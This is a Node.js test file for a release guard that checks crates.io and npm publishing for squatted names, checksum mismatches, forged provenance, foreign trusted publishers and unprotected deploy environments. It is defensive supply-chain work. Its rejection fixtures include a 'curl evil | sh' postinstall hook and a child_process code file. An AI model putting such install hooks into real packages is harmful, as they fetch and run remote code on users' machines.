// Unit tests for the release registry guard's decisions (`node --test scripts/release-registry-guard.test.mjs`).
import { test } from "node:test";
import assert from "node:assert/strict";
import { gzipSync } from "node:zlib";
import {
  DEFAULT_NPM_PUBLISHERS,
  DEFAULT_PROVENANCE,
  GITHUB_OIDC_ISSUER,
  signingIdentity,
  decideCrate,
  decideNpm,
  integrityHex,
  npmIntegrity,
  provenanceProblem,
  preflightCrate,
  preflightNpm,
  scopePackages,
  sha256Hex,
  requireExistingCrate,
  environmentProblem,
  environmentNotes,
  trustedPublisherProblem,
  stagePlaceholderProblem,
  stagePlaceholderTarballProblem,
  STAGE_PLACEHOLDER_DESCRIPTION,
} from "./release-registry-guard.mjs";

const expected = ["giacomocariello"];
const ours = { users: [{ login: "giacomocariello" }] };
const theirs = { users: [{ login: "squatter" }] };
const crateBytes = Buffer.from("the packaged crate");
const sum = sha256Hex(crateBytes);
const published = (login, checksum) => ({ version: { checksum, published_by: login ? { login } : null } });

const crate = (o) =>
  decideCrate({ name: "boatramp-sdk", version: "0.78.0", expected, localSha256: sum, ...o });

test("a brand-new crate name is published (claimed by this release)", () => {
  assert.equal(crate({ ownersStatus: 404, versionStatus: 404 }).action, "publish");
});

test("a new version of our crate is published", () => {
  assert.equal(crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 404 }).action, "publish");
});

test("our identical version is skipped (idempotent re-run)", () => {
  const d = crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: published("giacomocariello", sum) });
  assert.equal(d.action, "skip");
  // Checksums compare case-insensitively (hex).
  const up = crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: published("giacomocariello", sum.toUpperCase()) });
  assert.equal(up.action, "skip");
});

test("a squatted crate name FAILS, never skips (dependency confusion)", () => {
  const d = crate({ ownersStatus: 200, ownersJson: theirs, versionStatus: 200, versionJson: published("squatter", sum) });
  assert.equal(d.action, "fail");
  assert.match(d.reason, /foreign owner/);
  // Even when the squatter has not published this version yet: the name is not ours.
  assert.equal(crate({ ownersStatus: 200, ownersJson: theirs, versionStatus: 404 }).action, "fail");
});

test("a crate with ANY owner outside the release set FAILS, even co-owned and identical", () => {
  // The review's L5: a foreign co-owner could have published the very version we would skip.
  const coOwned = { users: [{ login: "giacomocariello" }, { login: "other" }] };
  for (const versionJson of [published("other", sum), published("giacomocariello", sum)]) {
    const d = crate({ ownersStatus: 200, ownersJson: coOwned, versionStatus: 200, versionJson });
    assert.equal(d.action, "fail");
    assert.match(d.reason, /outside the release set/);
  }
  assert.equal(crate({ ownersStatus: 200, ownersJson: coOwned, versionStatus: 404 }).action, "fail");
  assert.equal(crate({ ownersStatus: 200, ownersJson: { users: [] }, versionStatus: 404 }).action, "fail");
  assert.equal(crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: published(null, sum) }).action, "fail");
});

test("an existing version whose bytes differ from the local package FAILS", () => {
  const d = crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: published("giacomocariello", sha256Hex(Buffer.from("other"))) });
  assert.equal(d.action, "fail");
  assert.match(d.reason, /checksum/);
  // No local package to compare = no skip.
  assert.equal(crate({ localSha256: undefined, ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: published("giacomocariello", sum) }).action, "fail");
});

test("registry errors FAIL (no decision on a 5xx / rate limit)", () => {
  assert.equal(crate({ ownersStatus: 503, versionStatus: 404 }).action, "fail");
  assert.equal(crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 429 }).action, "fail");
  // A version that exists on a name with no owners record is not provably ours.
  assert.equal(crate({ ownersStatus: 404, versionStatus: 200, versionJson: published("giacomocariello", sum) }).action, "fail");
});

test("crate preflight: free or ours is ok, foreign or erroring fails", () => {
  assert.equal(preflightCrate({ name: "boatramp-sdk-build", ownersStatus: 404, expected }).action, "ok");
  assert.equal(preflightCrate({ name: "boatramp", ownersStatus: 200, ownersJson: ours, expected }).action, "ok");
  assert.equal(preflightCrate({ name: "boatramp-sdk", ownersStatus: 200, ownersJson: theirs, expected }).action, "fail");
  assert.equal(preflightCrate({ name: "boatramp-sdk", ownersStatus: 500, expected }).action, "fail");
});

const npmExpected = ["giacomocariello"];
const tgz = Buffer.from("the packed tarball");
const integrity = npmIntegrity(tgz);
const packument = (by, integ, maint = ["giacomocariello"]) => ({
  maintainers: maint.map((name) => ({ name, email: `${name}@example.test` })),
  versions: { "0.78.0": { _npmUser: { name: by }, dist: { integrity: integ } } },
});
/** An npm attestations response carrying a SLSA v1 provenance with these facts. */
const attestations = ({
  name = "pkg:npm/@boatramp/sdk@0.78.0",
  digest = integrityHex(integrity),
  repository = "https://github.com/BoatRamp/BoatRamp",
  path = ".github/workflows/release.yml",
  ref = "refs/tags/v0.78.0",
  predicateType = "https://slsa.dev/provenance/v1",
} = {}) => ({
  attestations: [
    {
      predicateType,
      bundle: {
        dsseEnvelope: {
          payload: Buffer.from(
            JSON.stringify({
              subject: [{ name, digest: { sha512: digest } }],
              predicate: { buildDefinition: { externalParameters: { workflow: { repository, path, ref } } } },
            }),
          ).toString("base64"),
        },
      },
    },
  ],
});
/** A stand-in for sigstore-js `verify`: accepts exactly the policy it was built for (the real
 * verifier is exercised end to end by `verify-selftest` in CI). Records every policy it saw. */
const policies = [];
const verifierFor = (identity) => async (_bundle, policy) => {
  policies.push(policy);
  if (policy.certificateIdentityURI !== identity || policy.certificateIssuer !== GITHUB_OIDC_ISSUER) {
    throw Object.assign(new Error("untrusted signer"), { code: "UNTRUSTED_SIGNER_ERROR" });
  }
};
const OUR_IDENTITY = "https://github.com/BoatRamp/BoatRamp/.github/workflows/release.yml@refs/tags/v0.78.0";
const npm = (o) =>
  decideNpm({
    name: "@boatramp/sdk",
    version: "0.78.0",
    expected: npmExpected,
    localIntegrity: integrity,
    attestationsJson: attestations(),
    verifyBundle: verifierFor(OUR_IDENTITY),
    ...o,
  });

test("npm: unclaimed or a new version publishes; our identical, release-provenanced tarball skips", async () => {
  assert.equal((await npm({ status: 404 })).action, "publish");
  assert.equal((await npm({ status: 200, packument: { maintainers: [{ name: "giacomocariello" }], versions: {} } })).action, "publish");
  assert.equal((await npm({ status: 200, packument: packument("giacomocariello", integrity) })).action, "skip");
  // The publisher NAME is irrelevant (Trusted Publishing publishes as "GitHub Actions"): the
  // provenance is what proves the build.
  assert.equal((await npm({ status: 200, packument: packument("GitHub Actions", integrity) })).action, "skip");
  // The URL-encoded purl form is the same package.
  assert.equal((await npm({ status: 200, packument: packument("x", integrity), attestationsJson: attestations({ name: "pkg:npm/%40boatramp/sdk@0.78.0" }) })).action, "skip");
});

test("npm: the provenance must be this repo's release workflow, on a tag, for these bytes (L5)", async () => {
  const ourPackument = packument("giacomocariello", integrity);
  for (const [why, att] of [
    ["no attestation", { attestations: [] }],
    ["only the publish attestation", attestations({ predicateType: "https://github.com/npm/attestation/tree/main/specs/publish/v0.1" })],
    ["another repository", attestations({ repository: "https://github.com/squatter/BoatRamp" })],
    ["another workflow", attestations({ path: ".github/workflows/evil.yml" })],
    ["a branch, not a tag", attestations({ ref: "refs/heads/main" })],
    ["another tag", attestations({ ref: "refs/tags/v0.77.0" })],
    ["a tag with a suffix (anchored)", attestations({ ref: "refs/tags/v0.78.0-evil" })],
    ["other bytes", attestations({ digest: "00" })],
    ["another package", attestations({ name: "pkg:npm/@boatramp/evil@0.78.0" })],
  ]) {
    const d = await npm({ status: 200, packument: ourPackument, attestationsJson: att });
    assert.equal(d.action, "fail", why);
  }
  assert.equal(
    await provenanceProblem({
      attestationsJson: attestations(),
      name: "@boatramp/sdk",
      version: "0.78.0",
      sha512Hex: integrityHex(integrity),
      expected: DEFAULT_PROVENANCE,
      verifyBundle: verifierFor(OUR_IDENTITY),
    }),
    undefined,
  );
});

test("npm: the bundle signature is verified locally, pinned to the version's own tag (L3)", async () => {
  policies.length = 0;
  const ours = packument("giacomocariello", integrity);
  assert.equal((await npm({ status: 200, packument: ours })).action, "skip");
  assert.deepEqual(policies.at(-1), { certificateIdentityURI: OUR_IDENTITY, certificateIssuer: GITHUB_OIDC_ISSUER });
  assert.equal(signingIdentity(DEFAULT_PROVENANCE, "0.78.0"), OUR_IDENTITY);
  // A signature that does not verify (wrong signer, forged statement) fails, whatever the
  // statement claims.
  for (const verifyBundle of [verifierFor("https://github.com/squatter/x/.github/workflows/release.yml@refs/tags/v0.78.0"), async () => {
    throw new Error("bad signature");
  }]) {
    const d = await npm({ status: 200, packument: ours, verifyBundle });
    assert.equal(d.action, "fail");
    assert.match(d.reason, /does not verify/);
  }
});

test("npm: a squatted package or a foreign/different version FAILS", async () => {
  assert.equal((await npm({ status: 200, packument: packument("squatter", integrity, ["squatter"]) })).action, "fail");
  assert.equal((await npm({ status: 200, packument: packument("giacomocariello", integrity, ["giacomocariello", "squatter"]) })).action, "fail");
  const d = await npm({ status: 200, packument: packument("giacomocariello", npmIntegrity(Buffer.from("x"))) });
  assert.equal(d.action, "fail");
  assert.match(d.reason, /integrity/);
  assert.equal((await npm({ status: 500 })).action, "fail");
});

test("npm preflight checks every package the scope search lists", () => {
  const search = { objects: [{ package: { name: "@boatramp/evil" } }, { package: { name: "@other/x" } }] };
  assert.deepEqual(scopePackages("@boatramp", ["@boatramp/sdk"], search), ["@boatramp/evil", "@boatramp/sdk"]);
  assert.equal(preflightNpm({ name: "@boatramp/sdk", status: 404, expected: npmExpected }).action, "ok");
  assert.equal(preflightNpm({ name: "@boatramp/evil", status: 200, packument: packument("squatter", integrity, ["squatter"]), expected: npmExpected }).action, "fail");
});

test("the default npm identities accept the published maintainer and still refuse any other", () => {
  // @boatramp/sdk is maintained by the owner's `boatramp` npm account (it published 0.80.0).
  const real = packument("boatramp", integrity, ["boatramp"]);
  assert.equal(preflightNpm({ name: "@boatramp/sdk", status: 200, packument: real, expected: DEFAULT_NPM_PUBLISHERS }).action, "ok");
  const coMaintained = packument("boatramp", integrity, ["boatramp", "someone-else"]);
  assert.equal(preflightNpm({ name: "@boatramp/sdk", status: 200, packument: coMaintained, expected: DEFAULT_NPM_PUBLISHERS }).action, "fail");
});

// ---- Trusted Publishing (crates.io) --------------------------------------------------------------

const viaTrustpub = (repository, provider = "github") => ({
  version: { checksum: sum, published_by: null, trustpub_data: { provider, repository, run_id: "1", sha: "abc" } },
});

test("crates.io: our identical version published by THIS repo's trusted publisher is skipped", () => {
  const d = crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: viaTrustpub("BoatRamp/BoatRamp") });
  assert.equal(d.action, "skip");
  assert.match(d.reason, /trusted publishing/);
});

test("crates.io: a trusted-publishing upload from any other repository or provider FAILS", () => {
  for (const vj of [viaTrustpub("squatter/BoatRamp"), viaTrustpub("BoatRamp/BoatRamp", "gitlab"), viaTrustpub(undefined)]) {
    const d = crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: vj });
    assert.equal(d.action, "fail");
    assert.match(d.reason, /trusted publisher/);
  }
  // Different bytes still fail even from our trusted publisher.
  const other = viaTrustpub("BoatRamp/BoatRamp");
  other.version.checksum = "00";
  assert.equal(crate({ ownersStatus: 200, ownersJson: ours, versionStatus: 200, versionJson: other }).action, "fail");
});

test("crates.io: the trusted-publishing release path refuses a crate that does not exist yet", () => {
  const d = requireExistingCrate({ name: "boatramp-new", ownersStatus: 404 });
  assert.equal(d.action, "fail");
  assert.match(d.reason, /cannot create a crate/);
  assert.equal(requireExistingCrate({ name: "boatramp", ownersStatus: 200 }).action, "ok");
});

// ---- Trusted Publishing (npm) --------------------------------------------------------------------

test("npm: a GitHub trusted publisher is accepted, any other provider refused", async () => {
  const tp = (id) => ({ name: "GitHub Actions", email: "npm-oidc-no-reply@github.com", trustedPublisher: { id, oidcConfigId: "x" } });
  assert.equal(trustedPublisherProblem({ _npmUser: tp("github") }), undefined);
  assert.equal(trustedPublisherProblem({ _npmUser: { name: "boatramp" } }), undefined);
  assert.match(trustedPublisherProblem({ _npmUser: tp("gitlab") }), /not GitHub Actions/);
  // End to end: a trusted-published version (published as "GitHub Actions") with our provenance skips;
  // the same with a GitLab trusted publisher fails.
  const pk = packument("GitHub Actions", integrity);
  pk.versions["0.78.0"]._npmUser = tp("github");
  assert.equal((await npm({ status: 200, packument: pk })).action, "skip");
  pk.versions["0.78.0"]._npmUser = tp("gitlab");
  assert.equal((await npm({ status: 200, packument: pk })).action, "fail");
});

// ---- npm staged-publishing placeholder -----------------------------------------------------------

/** A minimal ustar + gzip archive of `files` ({ path: content }). */
function makeTgz(files) {
  const blocks = [];
  for (const [path, content] of Object.entries(files)) {
    const data = Buffer.from(content);
    const h = Buffer.alloc(512);
    h.write(path, 0, "utf8");
    h.write("0000644\0", 100);
    h.write("0000000\0", 108);
    h.write("0000000\0", 116);
    h.write(data.length.toString(8).padStart(11, "0") + "\0", 124);
    h.write("00000000000\0", 136);
    h.write("        ", 148);
    h.write("0", 156);
    h.write("ustar\0", 257);
    h.write("00", 263);
    let sum = 0;
    for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, "0") + "\0 ", 148);
    blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return gzipSync(Buffer.concat(blocks));
}

const PKG = "@boatramp/sdk";
const stubJson = JSON.stringify({ name: PKG, version: "0.0.0-stage", stub: true, description: STAGE_PLACEHOLDER_DESCRIPTION });
const stubTgz = makeTgz({ "package/package.json": stubJson, "package/README.md": "# Temporary Holding Version\n" });
/** The placeholder manifest exactly as npm serves it (shape observed on real placeholders). */
const stubManifest = (over = {}) => ({
  name: PKG,
  version: "0.0.0-stage",
  _id: `${PKG}@0.0.0-stage`,
  stub: true,
  maintainers: [{ name: "boatramp", email: "staff@boatramp.cloud" }],
  dist: { shasum: "x", tarball: "https://registry.npmjs.org/@boatramp/sdk/-/sdk-0.0.0-stage.tgz", fileCount: 2, integrity: npmIntegrity(stubTgz), unpackedSize: 331 },
  _npmUser: { name: "boatramp", email: "staff@boatramp.cloud" },
  description: STAGE_PLACEHOLDER_DESCRIPTION,
  directories: {},
  ...over,
});
const placeholder = (o) => stagePlaceholderProblem({ name: PKG, version: "0.0.0-stage", manifest: stubManifest(), expected: DEFAULT_NPM_PUBLISHERS, ...o });

test("npm: our staged-publishing placeholder is benign (manifest and tarball)", () => {
  assert.equal(placeholder(), undefined);
  // Staged through Trusted Publishing, the placeholder's publisher is GitHub Actions.
  assert.equal(placeholder({ manifest: stubManifest({ _npmUser: { name: "GitHub Actions", trustedPublisher: { id: "github" } } }) }), undefined);
  assert.equal(stagePlaceholderTarballProblem({ name: PKG, tgz: stubTgz, integrity: npmIntegrity(stubTgz) }), undefined);
});

test("npm: anything but the exact placeholder is NOT treated as benign", () => {
  for (const [why, o] of [
    ["another version", { version: "0.0.1-stage" }],
    ["another package's manifest", { manifest: stubManifest({ name: "@boatramp/evil" }) }],
    ["not a stub", { manifest: stubManifest({ stub: false }) }],
    ["another description", { manifest: stubManifest({ description: "real code" }) }],
    ["install scripts", { manifest: stubManifest({ scripts: { postinstall: "curl evil | sh" } }) }],
    ["a bin", { manifest: stubManifest({ bin: { x: "x.js" } }) }],
    ["dependencies", { manifest: stubManifest({ dependencies: { evil: "1" } }) }],
    ["a big tarball", { manifest: stubManifest({ dist: { ...stubManifest().dist, fileCount: 40, unpackedSize: 900000 } }) }],
    ["a foreign publisher", { manifest: stubManifest({ _npmUser: { name: "squatter" } }) }],
    ["a GitLab trusted publisher", { manifest: stubManifest({ _npmUser: { name: "GitLab", trustedPublisher: { id: "gitlab" } } }) }],
  ]) {
    assert.notEqual(placeholder(o), undefined, why);
  }
});

test("npm: a placeholder tarball carrying code or other bytes is NOT benign", () => {
  const withCode = makeTgz({ "package/package.json": stubJson, "package/index.js": "require('child_process')" });
  const extraKey = makeTgz({ "package/package.json": JSON.stringify({ ...JSON.parse(stubJson), scripts: { preinstall: "x" } }) });
  const otherName = makeTgz({ "package/package.json": JSON.stringify({ ...JSON.parse(stubJson), name: "@boatramp/evil" }) });
  for (const [why, bytes] of [["a code file", withCode], ["install scripts", extraKey], ["another name", otherName]]) {
    assert.notEqual(stagePlaceholderTarballProblem({ name: PKG, tgz: bytes, integrity: npmIntegrity(bytes) }), undefined, why);
  }
  // Bytes that do not match the manifest's integrity.
  assert.match(stagePlaceholderTarballProblem({ name: PKG, tgz: withCode, integrity: npmIntegrity(stubTgz) }), /integrity/);
});

// ---- O-L4: a dist-tag on the staged placeholder ---------------------------------------------------

test("npm preflight fails while any dist-tag points to the staged placeholder", () => {
  const pk = (tags) => ({ ...packument("boatramp", integrity, ["boatramp"]), "dist-tags": tags });
  const pre = (tags) => preflightNpm({ name: "@boatramp/sdk", status: 200, packument: pk(tags), expected: DEFAULT_NPM_PUBLISHERS });
  assert.equal(pre({ latest: "0.80.0" }).action, "ok");
  for (const tags of [{ latest: "0.0.0-stage" }, { latest: "0.80.0", next: "0.0.0-stage" }]) {
    const d = pre(tags);
    assert.equal(d.action, "fail");
    assert.match(d.reason, /0\.0\.0-stage/);
  }
});

// ---- O-L3: the publish environments' protection ----------------------------------------------------

const protectedEnv = (o = {}) => ({
  protection_rules: [{ type: "required_reviewers", reviewers: [{ type: "User", reviewer: { login: "giacomocariello" } }] }, { type: "branch_policy" }],
  deployment_branch_policy: { protected_branches: false, custom_branch_policies: true },
  ...o,
});
const envCheck = (o = {}) =>
  environmentProblem({ name: "crates-io", envStatus: 200, env: protectedEnv(), policiesStatus: 200, policies: { branch_policies: [{ name: "v*", type: "tag" }] }, ...o });

test("a publish environment with required reviewers and only the v* tag rule passes", () => {
  assert.equal(envCheck(), undefined);
});

test("a publish environment without reviewers or without the v*-tags-only rule FAILS", () => {
  for (const [why, o] of [
    ["missing", { envStatus: 404 }],
    ["API error", { envStatus: 500 }],
    ["no reviewer rule", { env: protectedEnv({ protection_rules: [{ type: "branch_policy" }] }) }],
    ["a reviewer rule with nobody", { env: protectedEnv({ protection_rules: [{ type: "required_reviewers", reviewers: [] }] }) }],
    ["no ref restriction (any branch or tag)", { env: protectedEnv({ deployment_branch_policy: null }) }],
    ["protected branches instead of tags", { env: protectedEnv({ deployment_branch_policy: { protected_branches: true, custom_branch_policies: false } }) }],
    ["policy lookup failed", { policiesStatus: 403 }],
    ["no rules listed", { policies: { branch_policies: [] } }],
    ["a branch rule too", { policies: { branch_policies: [{ name: "v*", type: "tag" }, { name: "main", type: "branch" }] } }],
    ["a broader tag rule", { policies: { branch_policies: [{ name: "*", type: "tag" }] } }],
    ["v* as a BRANCH rule", { policies: { branch_policies: [{ name: "v*", type: "branch" }] } }],
  ]) {
    assert.notEqual(envCheck(o), undefined, why);
  }
});

test("an environment whose admins can bypass the reviewer passes with a note (L2)", () => {
  assert.equal(envCheck({ env: protectedEnv({ can_admins_bypass: true }) }), undefined);
  assert.deepEqual(environmentNotes({ name: "npm", env: protectedEnv({ can_admins_bypass: true }) }), ["admins can bypass the reviewer on npm"]);
  assert.deepEqual(environmentNotes({ name: "npm", env: protectedEnv({}) }), ["admins can bypass the reviewer on npm"]); // unknown = assume bypass
  assert.deepEqual(environmentNotes({ name: "npm", env: protectedEnv({ can_admins_bypass: false }) }), []);
  // Self-review stays allowed: a sole owner is both the tag pusher and the reviewer.
  const selfReview = protectedEnv({ protection_rules: [{ type: "required_reviewers", prevent_self_review: false, reviewers: [{ type: "User", reviewer: { login: "giacomocariello" } }] }] });
  assert.equal(envCheck({ env: selfReview }), undefined);
});
